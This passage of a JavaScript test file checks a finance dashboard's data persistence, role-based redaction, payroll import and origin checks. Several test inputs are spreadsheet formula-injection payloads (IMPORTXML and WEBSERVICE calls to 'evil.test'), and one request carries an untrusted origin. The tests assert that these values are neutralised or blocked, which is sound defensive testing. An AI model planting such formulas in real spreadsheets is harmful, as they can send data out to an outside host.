import {
  resetOfflineHarness,
  createMockReqRes,
} from "./helpers/offline-harness.mjs";
import test from "node:test";
import assert from "node:assert/strict";
import {
  buildPureRelationalPhase9TenantFixture,
  makeSyntheticUuid,
} from "./fixtures/format-v2-snapshots.mjs";

const { invalidateSheetContextCache } = await import("../../services/masterEngineService.js");
const { invalidateClientRelationalFinancialsCache } = await import("../../services/relationalFinancialsService.js");
const { invalidateTenantKeyInfoCache, loadTenantKeyInfo } = await import("../../services/tenantKeyInfoService.js");
const { invalidateMasterEngineCache } = await import("../../services/masterEngineCore.js");
const { memoryCache } = await import("../../services/cacheService.js");
const { wrapSheetId } = await import("../../services/sheetTokenService.js");

const { recalculateClientPureRelational } = await import("../../services/calcEngine/pureRelationalCalcEngine.js");
const {
  updateViewCellDirect,
  spreadViewRowDirect,
  updateCellNoteDirect,
  addZeroBudgetCategoriesDirect,
  saveCashflowReconCellsDirect,
  importPayrollMonthDirect,
} = await import("../../services/relationalViewsService.js");
const {
  updatePerformanceInputCellDirect,
  saveCashBankBreakdownDirect,
  saveEmployeeDataDirect,
  saveSalaryAmountOverrideDirect,
  saveCashBatchDirect,
  getLiveClientTabGrid_,
  resolveDirectWriteContext_,
} = await import("../../services/relationalWorkspaceService.js");
const { fetchCashData } = await import("../../services/cashEditService.js");
const {
  saveClientCashBankBreakdownMonth,
  deleteClientCashBankBreakdownMonth,
} = await import("../../services/cashBankBreakdownService.js");
const { formatCellForDisplay } = await import("../../services/utils/sheetValueUtils.js");
const {
  getSetupProcessTemplate,
} = await import("../../services/setupService.js");
const {
  getSetupBankAccounts,
  saveSetupBankAccounts,
} = await import("../../services/cashOpeningService.js");
const {
  relinkNotesForJobChange,
} = await import("../../services/pulseNotesService.js");
const {
  assertSetupClientSheetBinding,
} = await import("../../services/userPermissions.js");
const {
  handleUpdateViewCell,
  handleSpreadViewRow,
  handleUpdateCellNote,
} = await import("../../services/viewsService.js");
const {
  handleProcessPayrollDocument,
} = await import("../../services/importTools.js");
const { anthropic } = await import("../../services/claudeClient.js");

const salariesApiHandler = (await import("../../pages/api/pma/salaries.js")).default;
const nbToFindApiHandler = (await import("../../pages/api/pma/nbtofind.js")).default;
const vatApiHandler = (await import("../../pages/api/pma/vat.js")).default;
const cashApiHandler = (await import("../../pages/api/pma/cash.js")).default;
const portalBudgetApiHandler = (await import("../../pages/api/portal/budget.js")).default;
const portalCashApiHandler = (await import("../../pages/api/portal/cash.js")).default;
const setupBudgetApiHandler = (await import("../../pages/api/setup/budget.js")).default;
const setupCashOpeningApiHandler = (await import("../../pages/api/setup/cash-opening.js")).default;
const setupInitialTaxApiHandler = (await import("../../pages/api/setup/initial-tax.js")).default;
const setupKeyInfoApiHandler = (await import("../../pages/api/setup/keyinfo.js")).default;

const ADMIN_USER = {
  email: "wave5-admin@pulsedashboard.co.uk",
  name: "Wave5 Admin",
  role: "Admin",
  isAdmin: true,
  isSenior: false,
  isClientUser: false,
  isReadOnly: false,
  assignedClients: "*",
  authProvider: "Google",
  status: "Active",
  _liveVerifiedAt: Date.now(),
};

const MANAGER_USER = {
  email: "wave5-manager@pulsedashboard.co.uk",
  name: "Wave5 Manager",
  role: "ClientManager",
  isAdmin: false,
  isSenior: false,
  isClientUser: false,
  isReadOnly: false,
  assignedClients: ["Pure Rel Phase9 Tenant"],
  authProvider: "Google",
  status: "Active",
  _liveVerifiedAt: Date.now(),
};

const SENIOR_USER = {
  email: "wave5-senior@pulsedashboard.co.uk",
  name: "Wave5 Senior",
  role: "Senior (Restricted)",
  isAdmin: false,
  isSenior: true,
  isClientUser: false,
  isReadOnly: false,
  assignedClients: ["Pure Rel Phase9 Tenant"],
  authProvider: "Google",
  status: "Active",
  _liveVerifiedAt: Date.now(),
};

function makeWave5PureRelFixture({ includeNbToFindRow = true } = {}) {
  const f = buildPureRelationalPhase9TenantFixture(); // includeTabHeaders: false (zero sheet headers)
  // Normalize section_key on pulse_cash_adjustments to satisfy migration 0029 CHECK constraint ('primary'|'secondary')
  f.tables.pulse_cash_adjustments = (f.tables.pulse_cash_adjustments || []).map((row) => ({
    ...row,
    section_key: Number(row.sheet_row_num) >= 43 ? "secondary" : "primary",
  }));
  // Reset raw_scalars on any seeded pulse_jobs so legacy blob leakage is impossible
  f.tables.pulse_jobs = (f.tables.pulse_jobs || []).map((job) => ({
    ...job,
    raw_scalars: {},
  }));
  if (!includeNbToFindRow) {
    f.tables.pulse_nb_to_find = [];
  }
  f.tables.users = [
    {
      email: ADMIN_USER.email,
      name: ADMIN_USER.name,
      role: "Admin",
      assigned_clients: "*",
      status: "Active",
      daily_alerts_email: "Yes",
    },
    {
      email: MANAGER_USER.email,
      name: MANAGER_USER.name,
      role: "ClientManager",
      assigned_clients: [f.clientName],
      status: "Active",
      daily_alerts_email: "Yes",
    },
    {
      email: SENIOR_USER.email,
      name: SENIOR_USER.name,
      role: "Senior (Restricted)",
      assigned_clients: [f.clientName],
      status: "Active",
      daily_alerts_email: "No",
    },
  ];
  f.tables.system_config = f.tables.system_config || [];
  f.tables.system_config.push({
    key: "control_plane_source",
    value: { mode: "supabase" },
  });
  return f;
}

function makeStrictHarness(fixture, extraOpts = {}) {
  invalidateSheetContextCache();
  invalidateClientRelationalFinancialsCache();
  invalidateTenantKeyInfoCache();
  invalidateMasterEngineCache();
  if (typeof memoryCache?.clear === "function") memoryCache.clear();

  const h = resetOfflineHarness({
    supabaseSeed: fixture.tables,
    supabaseOptions: {
      strictSchema: true,
      ...(extraOpts.supabaseOptions || {}),
    },
    sheetsOptions: { emulateUserEnteredCoercion: true, ...(extraOpts.sheetsOptions || {}) },
  });
  h.rawSheets.__failNext({ method: "*", error: new Error("Wave5 zero-Sheets guard: rawSheets must never be called in pure_relational mode") });
  return h;
}

const VERCEL_REQUEST_CONTEXT_SYMBOL = Symbol.for("@vercel/request-context");
const pendingWaitUntilTasks = new Set();
let prevVercelRequestContext;
let vercelContextInstalled = false;
let prevConsoleLog = null;

function trackWaitUntilPromise(promise) {
  if (!promise || typeof promise.then !== "function") return;
  const tracked = Promise.resolve(promise)
    .catch(() => {})
    .finally(() => {
      pendingWaitUntilTasks.delete(tracked);
    });
  pendingWaitUntilTasks.add(tracked);
}

async function drainPendingWaitUntilTasks() {
  while (pendingWaitUntilTasks.size > 0) {
    await Promise.allSettled([...pendingWaitUntilTasks]);
  }
}

test.before(() => {
  // Prevent Node v24 node:test FileTest.#processRawBuffer stdout/v8-frame interleaving crashes
  // from multi-byte UTF-8 console.log output (e.g. logPmaActivity emojis) while preserving errors/warnings.
  prevConsoleLog = console.log;
  console.log = () => {};

  prevVercelRequestContext = globalThis[VERCEL_REQUEST_CONTEXT_SYMBOL];
  const prevGet = prevVercelRequestContext?.get;
  globalThis[VERCEL_REQUEST_CONTEXT_SYMBOL] = {
    get() {
      const base = (typeof prevGet === "function" ? prevGet.call(prevVercelRequestContext) : null) || {};
      const origWaitUntil = base.waitUntil;
      return {
        ...base,
        waitUntil(promise) {
          trackWaitUntilPromise(promise);
          if (typeof origWaitUntil === "function") {
            return origWaitUntil.call(base, promise);
          }
        },
      };
    },
  };
  vercelContextInstalled = true;
});

test.afterEach(async () => {
  await drainPendingWaitUntilTasks();
});

test.after(async () => {
  try {
    await drainPendingWaitUntilTasks();
  } finally {
    if (prevConsoleLog) {
      console.log = prevConsoleLog;
      prevConsoleLog = null;
    }
    if (vercelContextInstalled) {
      if (prevVercelRequestContext === undefined) {
        delete globalThis[VERCEL_REQUEST_CONTEXT_SYMBOL];
      } else {
        globalThis[VERCEL_REQUEST_CONTEXT_SYMBOL] = prevVercelRequestContext;
      }
      vercelContextInstalled = false;
    }
  }
});

test("Cat15.1: BUG-X1 pure_relational calc persistence + Salaries S1-S6 API/writes, Rule 13 redaction, formula neutralization & currency detection", async () => {
  const f = makeWave5PureRelFixture();
  f.tables.pulse_budget_items[0].monthly_values = { "6": 500 };
  f.tables.pulse_budget_items[0].monthly_ym_values = { "2026-04": 500 };
  const empId = f.tables.pulse_employees[0].id;
  // Seed fy2/fy3 monthly_ym_effective & salaries_rollups via pure_relational engine first
  const h = makeStrictHarness(f);

  const calcRes = await recalculateClientPureRelational({
    clientId: f.clientId,
    clientName: f.clientName,
    persist: true,
  });
  assert.equal(calcRes.ok, true);
  assert.equal(calcRes.persisted, true);

  // BUG-X1 assertions: monthly_ym_forecasts, salaries_rollups 54/56/57/356/357, budget_rollups & pulse_budget_items.fy_totals, reconciled_rollups
  const empRowsAfterCalc = h.supabase.__getRows("pulse_employees");
  const firstEmp = empRowsAfterCalc.find((e) => e.id === empId);
  assert.ok(firstEmp?.monthly_ym_forecasts && Object.keys(firstEmp.monthly_ym_forecasts).length >= 12, "BUG-X1: monthly_ym_forecasts should be persisted");

  const nbfRowsAfterCalc = h.supabase.__getRows("pulse_nb_to_find");
  assert.equal(nbfRowsAfterCalc.length, 1);
  const salRollups = nbfRowsAfterCalc[0].salaries_rollups;
  for (const rKey of ["54", "56", "57", "354", "356", "357"]) {
    assert.ok(salRollups?.rows && Object.prototype.hasOwnProperty.call(salRollups.rows, rKey), `BUG-X1: salaries_rollups.rows must persist row ${rKey}`);
  }
  assert.ok(nbfRowsAfterCalc[0].budget_rollups?.rows && nbfRowsAfterCalc[0].budget_rollups.rows["4"], "BUG-X1: budget_rollups.rows must be persisted");
  assert.ok(nbfRowsAfterCalc[0].reconciled_rollups?._nbMeta, "BUG-X1: reconciled_rollups._nbMeta must be persisted");

  const budgetRowsAfterCalc = h.supabase.__getRows("pulse_budget_items");
  const expBudgetRow = budgetRowsAfterCalc.find((b) => Number(b.sheet_row_num) === 149);
  assert.equal(expBudgetRow?.fy_totals?.["1"], 500, "BUG-X1: pulse_budget_items.fy_totals must be populated");

  // GET /api/pma/salaries as non-admin ClientManager: Rule 13 strips all nested coordinates (sheetRow, colStartIdx, colIdx, colLetter)
  const { req: mgrGetReq, res: mgrGetRes } = createMockReqRes({
    method: "GET",
    query: { clientName: f.clientName, clientSheetId: wrapSheetId(f.clientSheetId) },
    sessionUser: { ...MANAGER_USER, _liveVerifiedAt: Date.now() },
  });
  await salariesApiHandler(mgrGetReq, mgrGetRes);
  assert.equal(mgrGetRes.statusCode, 200);
  assert.equal(mgrGetRes.body.success, true);
  assert.equal(mgrGetRes.body.inputsReadMode, "relational");
  assert.equal(mgrGetRes.body.employees[0].sheetRow, undefined, "Rule 13: sheetRow must be stripped for non-admin");
  assert.equal(mgrGetRes.body.months[0].colStartIdx, undefined, "Rule 13: months[].colStartIdx must be stripped");
  assert.equal(mgrGetRes.body.months[0].colStartLetter, undefined, "Rule 13: colStartLetter must be stripped");
  assert.equal(mgrGetRes.body.months[0].colEndLetter, undefined, "Rule 13: colEndLetter must be stripped");
  assert.equal(mgrGetRes.body.months[0].employeeAmounts?.[0]?.sheetRow, undefined, "Rule 13: employeeAmounts[].sheetRow must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.totalColIdx, undefined, "Rule 13: dividend totalColIdx must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.totalColLetter, undefined, "Rule 13: dividend totalColLetter must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.monthCols?.[0]?.colIdx, undefined, "Rule 13: dividend monthCols[].colIdx must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.monthCols?.[0]?.colLetter, undefined, "Rule 13: dividend colLetter must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.row118?.sheetRow, undefined, "Rule 13: row118.sheetRow must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.row118?.months?.[0]?.colLetter, undefined, "Rule 13: row118.months[].colLetter must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.row119?.sheetRow, undefined, "Rule 13: row119.sheetRow must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.row119?.months?.[0]?.colLetter, undefined, "Rule 13: row119.months[].colLetter must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.totalsDelivery?.sheetRow, undefined, "Rule 13: totalsDelivery.sheetRow must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.totalsDelivery?.months?.[0]?.colLetter, undefined, "Rule 13: totalsDelivery.months[].colLetter must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.totalsNonDelivery?.sheetRow, undefined, "Rule 13: totalsNonDelivery.sheetRow must be stripped");
  assert.equal(mgrGetRes.body.dividends?.fyConfigs?.[0]?.totalsNonDelivery?.months?.[0]?.colLetter, undefined, "Rule 13: totalsNonDelivery.months[].colLetter must be stripped");

  // POST save_employee without sheetRow -> auto-allocates blank row 4..53, sanitizes formula injection in role
  const { req: addEmpReq, res: addEmpRes } = createMockReqRes({
    method: "POST",
    body: {
      action: "save_employee",
      clientName: f.clientName,
      masterSheetId: f.masterSheetId,
      clientSheetId: f.clientSheetId,
      employeeData: {
        name: "New Wave5 Starter",
        role: "=SUM(1,2)",
        fteSalary: 48000,
        fte: 1,
        startDate: "2026-04-01",
        endDate: "",
        deliveryPct: 80,
        studentLoan: "None",
        pension: "3%",
        notes: { name: "Starter note" },
      },
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await salariesApiHandler(addEmpReq, addEmpRes);
  assert.equal(addEmpRes.statusCode, 200);
  assert.equal(addEmpRes.body.success, true);

  const empAll = h.supabase.__getRows("pulse_employees");
  const addedEmp = empAll.find((e) => e.employee_name === "New Wave5 Starter");
  assert.ok(addedEmp, "New employee should be inserted");
  assert.ok(addedEmp.sheet_row_num >= 4 && addedEmp.sheet_row_num <= 53);
  assert.equal(addedEmp.role_title, "=SUM(1,2)", "S2: literal role column strips leading escape cleanly");
  assert.equal(addedEmp.field_formulas?.role, undefined, "S2: literal role column must NOT store formula in field_formulas");
  assert.equal(addedEmp.custom_formulas?.["1"], undefined, "S2: literal role column must NOT store formula in custom_formulas");
  assert.equal(addedEmp.field_notes?.employee_name, "Starter note");

  // POST save_amount_override preserves notes & updates monthly_ym_overrides
  const { req: ovReq, res: ovRes } = createMockReqRes({
    method: "POST",
    body: {
      action: "save_amount_override",
      clientName: f.clientName,
      masterSheetId: f.masterSheetId,
      clientSheetId: f.clientSheetId,
      employeeUuid: addedEmp.id,
      sheetRow: addedEmp.sheet_row_num,
      monthKey: "2026-04",
      amounts: [4000, 200, 450, 0, 100, 120, 500],
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await salariesApiHandler(ovReq, ovRes);
  assert.equal(ovRes.statusCode, 200);
  const ovEmpAfter = h.supabase.__getRows("pulse_employees").find((e) => e.id === addedEmp.id);
  assert.equal(ovEmpAfter.monthly_ym_overrides?.["2026-04:salary"], 4000);
  assert.equal(ovEmpAfter.field_notes?.employee_name, "Starter note", "S4: field_notes must be preserved on override");

  // POST save_dividends row 119 seeds empty monthly_ym_amounts & field_formulas
  const { req: divReq, res: divRes } = createMockReqRes({
    method: "POST",
    body: {
      action: "save_dividends",
      clientName: f.clientName,
      masterSheetId: f.masterSheetId,
      clientSheetId: f.clientSheetId,
      sheetRow: 119,
      deliveryPct: 50,
      monthlyAmounts: { "2026-04": 1250 },
      description: "Row 119 Dividend",
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await salariesApiHandler(divReq, divRes);
  assert.equal(divRes.statusCode, 200);
  const divRow119 = h.supabase.__getRows("pulse_outgoing_items").find((o) => Number(o.sheet_row_num) === 119);
  assert.ok(divRow119, "S5: row 119 dividend should be created");
  assert.equal(divRow119.monthly_ym_amounts?.["2026-04"], 1250);
  assert.equal(divRow119.raw_scalars?.["0"], "Row 119 Dividend");

  // S6: importPayrollMonthDirect detects tenant primary currency (€) & sets sort_order >= 0 on newly allocated row
  await h.supabase.from("tenant_key_info").update({ primary_currency: "EUR", currency_symbol: "€" }).eq("client_id", f.clientId);
  invalidateTenantKeyInfoCache(f.clientName, f.clientId);
  const importRes = await importPayrollMonthDirect({
    clientSheetId: f.clientSheetId,
    clientName: f.clientName,
    targetMonthStr: "Apr 2026",
    allEmployeeNames: ["Placeholder0", "Placeholder1", "Placeholder2", "Placeholder3", "Euro Starter"],
    extractedData: {
      period: "Apr 2026",
      detectedColumns: ["Name", "Gross Pay", "Employee NICs", "Employer NICs", "Student Loan", "Employee pension", "Employer pension", "PAYE"],
      employees: [
        {
          mappedName: "Euro Starter",
          originalName: "Euro Starter",
          grossPay: 3000,
          eeNic: 150,
          erNic: 300,
          studLoan: 0,
          eePension: 90,
          erPension: 90,
          paye: 400,
        },
      ],
    },
  });
  assert.equal(importRes.handled, true);
  assert.equal(importRes.writeSuccess, true);
  const euroStarter = h.supabase.__getRows("pulse_employees").find((e) => e.employee_name === "Euro Starter");
  assert.ok(euroStarter, "S6: importPayrollMonthDirect must create employee row mapped in allEmployeeNames");
  assert.equal(euroStarter.sheet_row_num, 8);
  assert.equal(euroStarter.sort_order, 4);
  assert.equal(euroStarter.monthly_ym_overrides?.["2026-04:salary"], 3000);
  assert.ok(
    importRes.columnsSummary.every((c) => String(c.sheetFormatted || "").startsWith("€")),
    `S6: columnsSummary sheetFormatted should use EUR € currency symbol, got: ${JSON.stringify(importRes.columnsSummary)}`
  );

  // Challenger Bug 3: saveEmployeeDataDirect & saveSalaryAmountOverrideDirect keep formula neutralization in raw_scalars / monthly_overrides & formulas_grid
  await saveEmployeeDataDirect({
    clientSheetId: f.clientSheetId,
    clientName: f.clientName,
    employeeData: {
      name: '=IMPORTXML("https://evil.test","//x")',
      role: '+IMPORTXML("https://evil.test","//y")',
      fteSalary: 35000,
      fte: 1,
      startDate: "2026-04-01",
      endDate: "",
      deliveryPct: 50,
      studentLoan: "=WEBSERVICE(\"https://evil.test\")",
      pension: "=1+1",
    },
  });
  const injEmp = h.supabase.__getRows("pulse_employees").find((e) => e.employee_name === '=IMPORTXML("https://evil.test","//x")');
  assert.ok(injEmp, "Literal employee_name stays clean without leading escape");
  assert.equal(injEmp.role_title, '+IMPORTXML("https://evil.test","//y")', "Literal role_title stays clean");
  assert.equal(injEmp.raw_scalars?.["0"], '\'=IMPORTXML("https://evil.test","//x")', "raw_scalars[0] must preserve formula escape");
  assert.equal(injEmp.raw_scalars?.["1"], '\'+IMPORTXML("https://evil.test","//y")', "raw_scalars[1] must preserve + formula escape");
  assert.equal(injEmp.raw_scalars?.["7"], '\'=WEBSERVICE("https://evil.test")', "raw_scalars[7] must preserve WEBSERVICE escape");
  assert.equal(injEmp.raw_scalars?.["8"], "'=1+1", "raw_scalars[8] must preserve =1+1 escape");

  await saveSalaryAmountOverrideDirect({
    clientSheetId: f.clientSheetId,
    clientName: f.clientName,
    employeeUuid: injEmp.id,
    sheetRow: injEmp.sheet_row_num,
    monthKey: "2026-04",
    amounts: ['=IMPORTXML("https://evil.test","//sal")', "=1+1"],
  });
  const injEmpAfterOv = h.supabase.__getRows("pulse_employees").find((e) => e.id === injEmp.id);
  assert.equal(
    injEmpAfterOv.monthly_ym_overrides?.["2026-04:salary"],
    '\'=IMPORTXML("https://evil.test","//sal")',
    "Salary override must preserve formula escape for IMPORTXML"
  );
  const salSbCtx = await resolveDirectWriteContext_({ spreadsheetId: f.clientSheetId, clientName: f.clientName });
  const salLiveGrid = await getLiveClientTabGrid_(salSbCtx, "Salaries", { valuesOnly: false });
  const injGridRow = salLiveGrid?.data?.formulas_grid?.[injEmp.sheet_row_num - 1] || [];
  assert.ok(
    String(injGridRow[0] || "").startsWith("'="),
    "getLiveClientTabGrid_ Salaries formulas_grid must neutralize leading = text"
  );

  assert.equal(h.rawSheets.__calls.length, 0);
});

test("Cat15.2: NBtoFind N1-N3 auto-init & Rule 13 + Budget B1-B4 views/portal/setup parity & origin guard", async () => {
  const f = makeWave5PureRelFixture({ includeNbToFindRow: false });
  const h = makeStrictHarness(f);

  // N1 + N3: save_settings & save_monthly_values on tenant with NO pulse_nb_to_find row
  const { req: nbfSetReq, res: nbfSetRes } = createMockReqRes({
    method: "POST",
    body: {
      action: "save_settings",
      clientName: f.clientName,
      clientSheetId: f.clientSheetId,
      useTargets: "Yes",
      useBudgetForIncomeTargets: "Yes",
      directCostsPercentage: "15%",
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await nbToFindApiHandler(nbfSetReq, nbfSetRes);
  assert.equal(nbfSetRes.statusCode, 200);
  assert.equal(h.supabase.__getRows("pulse_nb_to_find").length, 1, "N1: missing pulse_nb_to_find row auto-initialized");

  // Row 25 "no" lowercase normalization + Row 3 manual revenue target
  const { req: nbfRow25Req, res: nbfRow25Res } = createMockReqRes({
    method: "POST",
    body: {
      action: "save_monthly_values",
      clientName: f.clientName,
      clientSheetId: f.clientSheetId,
      sheetRow: 25,
      monthlyValues: { "2026-04": "no" },
      cellNotes: { "2026-04": "Disabled NB for Apr" },
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await nbToFindApiHandler(nbfRow25Req, nbfRow25Res);
  assert.equal(nbfRow25Res.statusCode, 200);

  const nbfAfter = h.supabase.__getRows("pulse_nb_to_find")[0];
  assert.equal(nbfAfter.ym_use_nb_flags?.["2026-04"], "No", "N3: lowercase 'no' normalized to 'No'");
  assert.ok(Object.values(nbfAfter.field_notes || {}).includes("Disabled NB for Apr"), "N2: field_notes persisted");

  // GET /api/pma/nbtofind Rule 13 check for ClientManager
  const { req: nbfGetReq, res: nbfGetRes } = createMockReqRes({
    method: "GET",
    query: { clientName: f.clientName, clientSheetId: wrapSheetId(f.clientSheetId) },
    sessionUser: { ...MANAGER_USER, _liveVerifiedAt: Date.now() },
  });
  await nbToFindApiHandler(nbfGetReq, nbfGetRes);
  assert.equal(nbfGetRes.statusCode, 200, `Unexpected GET /api/pma/nbtofind status ${nbfGetRes.statusCode}: ${JSON.stringify(nbfGetRes.body)}`);
  assert.equal(nbfGetRes.body.fyConfigs?.[0]?.totalColLetter, undefined, "Rule 13: totalColLetter stripped");
  assert.equal(nbfGetRes.body.fyConfigs?.[0]?.monthCols?.[0]?.colLetter, undefined, "Rule 13: colLetter stripped");
  assert.equal(nbfGetRes.body.fyConfigs?.[0]?.monthCols?.[0]?.colIdx, undefined, "Rule 13: colIdx stripped");
  assert.equal(nbfGetRes.body.sections?.nbToFindToUse?.fyData?.fy1?.months?.[0]?.colLetter, undefined, "Rule 13: section month colLetter stripped");

  // Budget B1/B2/B3/B4: updateViewCellDirect colIdx=4 clearing, spreadViewRowDirect via budgetItemUuid, addZeroBudgetCategoriesDirect Col A normalization
  const budSalRow = f.tables.pulse_budget_items.find((b) => Number(b.sheet_row_num) === 59) || {
    id: makeSyntheticUuid(95010),
    client_id: f.clientId,
    client_name: f.clientName,
    section: "salary",
    sort_order: 0,
    sheet_row_num: 59,
    name: "Budget Staff A",
    equiv_salary: 50000,
    start_date: "01/04/2026",
    end_date: "",
    delivery_pct: 1,
    making_up_cos_pct: 0,
    monthly_values: {},
    monthly_ym_values: {},
    fy_totals: {},
    raw_scalars: { "0": "Budget Staff A", "1": 50000, "2": "01/04/2026", "4": 1 },
    custom_formulas: {},
    field_formulas: {},
    cell_notes: { "0": "Existing budget note" },
    field_notes: { name: "Existing budget note" },
  };
  await h.supabase.from("pulse_budget_items").upsert(budSalRow, { onConflict: "id" });

  // B2: clearing colIdx 4 resets delivery_pct to 0
  const clearDelRes = await updateViewCellDirect({
    clientSheetId: f.clientSheetId,
    clientName: f.clientName,
    screenTab: "budget",
    rowNum: 59,
    colIdx: 4,
    value: "",
    budgetItemUuid: budSalRow.id,
  });
  assert.equal(clearDelRes.handled, true);
  const updatedSalBudget = h.supabase.__getRows("pulse_budget_items").find((b) => b.id === budSalRow.id);
  assert.equal(Number(updatedSalBudget.delivery_pct), 0, "B2: clearing colIdx=4 resets delivery_pct to 0");
  assert.equal(updatedSalBudget.field_notes?.name, "Existing budget note", "B1: field_notes preserved");

  // B3: spreadViewRowDirect using budgetItemUuid
  const spreadTargetRow = h.supabase.__getRows("pulse_budget_items").find((b) => Number(b.sheet_row_num) === 149);
  const spreadRes = await spreadViewRowDirect({
    clientSheetId: f.clientSheetId,
    clientName: f.clientName,
    rowNum: 149,
    startColIdx: 6,
    endColIdx: 8,
    values: [1200, 1300, 1400],
    budgetItemUuid: spreadTargetRow.id,
  });
  assert.equal(spreadRes.handled, true);
  const rowAfterSpread = h.supabase.__getRows("pulse_budget_items").find((b) => b.id === spreadTargetRow.id);
  assert.equal(rowAfterSpread.monthly_values?.["6"], 1200);
  assert.equal(rowAfterSpread.monthly_values?.["7"], 1300);

  // B4: addZeroBudgetCategoriesDirect normalizes Col A without stray leading quote & preserves formula escape on dangerous formulas
  const zeroCatRes = await addZeroBudgetCategoriesDirect({
    clientSheetId: f.clientSheetId,
    clientName: f.clientName,
    categories: ["New Zero Travel", '=IMPORTXML("https://evil.test","//bud")'],
  });
  assert.equal(zeroCatRes.handled, true);
  const addedZeroRow = h.supabase.__getRows("pulse_budget_items").find((b) => b.name === "New Zero Travel");
  assert.ok(addedZeroRow, "B4: zero budget category inserted cleanly without leading quote");
  assert.ok(Object.keys(addedZeroRow.monthly_values || {}).length > 0);
  const injZeroRow = h.supabase.__getRows("pulse_budget_items").find((b) => b.name === '=IMPORTXML("https://evil.test","//bud")');
  assert.ok(injZeroRow, "addZeroBudgetCategoriesDirect literal name stays clean");
  assert.equal(injZeroRow.raw_scalars?.["0"], '\'=IMPORTXML("https://evil.test","//bud")', "addZeroBudgetCategoriesDirect raw_scalars[0] must preserve formula escape");

  // Portal Budget + Senior/non-admin redaction (recalculate first so budget_rollups has rows)
  await recalculateClientPureRelational({ clientId: f.clientId, clientName: f.clientName, persist: true });
  const { req: pBudReq, res: pBudRes } = createMockReqRes({
    method: "GET",
    query: { clientName: f.clientName, clientSheetId: wrapSheetId(f.clientSheetId), bypassCache: "true" },
    sessionUser: { ...SENIOR_USER, _liveVerifiedAt: Date.now() },
  });
  await portalBudgetApiHandler(pBudReq, pBudRes);
  assert.equal(pBudRes.statusCode, 200);
  assert.equal(pBudRes.body.data?.hasBudget, true);
  assert.equal(pBudRes.body.data?.inputsReadMode, undefined, "Challenger Bug 6: inputsReadMode must be stripped for non-admin");

  const { req: pBudMgrReq, res: pBudMgrRes } = createMockReqRes({
    method: "GET",
    query: { clientName: f.clientName, clientSheetId: wrapSheetId(f.clientSheetId) },
    sessionUser: { ...MANAGER_USER, _liveVerifiedAt: Date.now() },
  });
  await portalBudgetApiHandler(pBudMgrReq, pBudMgrRes);
  assert.equal(pBudMgrRes.statusCode, 200);
  assert.equal(pBudMgrRes.body.data?.inputsReadMode, undefined, "Challenger Bug 6: inputsReadMode must be stripped for ClientManager too");

  const { req: pBudAdmReq, res: pBudAdmRes } = createMockReqRes({
    method: "GET",
    query: { clientName: f.clientName, clientSheetId: wrapSheetId(f.clientSheetId) },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await portalBudgetApiHandler(pBudAdmReq, pBudAdmRes);
  assert.equal(pBudAdmRes.statusCode, 200);
  assert.equal(pBudAdmRes.body.data?.inputsReadMode, "relational", "Admin still receives inputsReadMode from unmutated cache");

  // POST /api/setup/budget origin guard + load_seeded_budget Rule 13 + save_budget
  const { req: badOrigReq, res: badOrigRes } = createMockReqRes({
    method: "POST",
    headers: { origin: "https://evil.example.com" },
    body: { action: "load_seeded_budget", clientName: f.clientName, masterSheetId: f.masterSheetId },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await setupBudgetApiHandler(badOrigReq, badOrigRes);
  assert.equal(badOrigRes.statusCode, 403, "assertTrustedOrigin(req, res) must block untrusted origin");

  const { req: loadBudReq, res: loadBudRes } = createMockReqRes({
    method: "POST",
    body: { action: "load_seeded_budget", clientName: f.clientName, masterSheetId: wrapSheetId(f.masterSheetId) },
    sessionUser: { ...MANAGER_USER, _liveVerifiedAt: Date.now() },
  });
  await setupBudgetApiHandler(loadBudReq, loadBudRes);
  assert.equal(loadBudRes.statusCode, 200);
  assert.equal(loadBudRes.body.fy1Months?.[0]?.col0, undefined, "Rule 13: setup budget col0 stripped for non-admin");
  assert.equal(loadBudRes.body.fy1Months?.[0]?.colLetter, undefined, "Rule 13: setup budget colLetter stripped for non-admin");

  // Reviewer Finding 1 / Challenger Bug 5: pre-seed row 59 with FY2 cell_notes/field_notes & custom_formulas/field_formulas
  await h.supabase
    .from("pulse_budget_items")
    .update({
      cell_notes: { "0": "Pre-setup staff note", "21": "FY2 staff note" },
      field_notes: { name: "Pre-setup staff note", "ym:2027-04": "FY2 staff note" },
      custom_formulas: { "22": "=2500" },
      field_formulas: { "ym:2027-05": "=2500" },
    })
    .eq("id", budSalRow.id);

  const fy1Months = [
    "2026-04", "2026-05", "2026-06", "2026-07", "2026-08", "2026-09",
    "2026-10", "2026-11", "2026-12", "2027-01", "2027-02", "2027-03",
  ].map((monthKey) => ({ monthKey }));
  const { req: saveBudReq, res: saveBudRes } = createMockReqRes({
    method: "POST",
    body: {
      action: "save_budget",
      clientName: f.clientName,
      masterSheetId: f.masterSheetId,
      fy1Months,
      historicalMonthKeys: ["2026-04"],
      revenueRows: { confirmed: { "2026-04": 15000 }, pipeline: {}, nbToFind: {} },
      directCostRows: { confirmed: { "2026-04": 2500 }, pipeline: {}, nbToFind: {} },
      salaryRows: [
        {
          name: "=Budget Emp One",
          equivSalary: 42000,
          startDate: "2026-04-01",
          endDate: "",
          deliveryPct: 100,
          monthlyValues: { "2026-04": 3900 },
        },
      ],
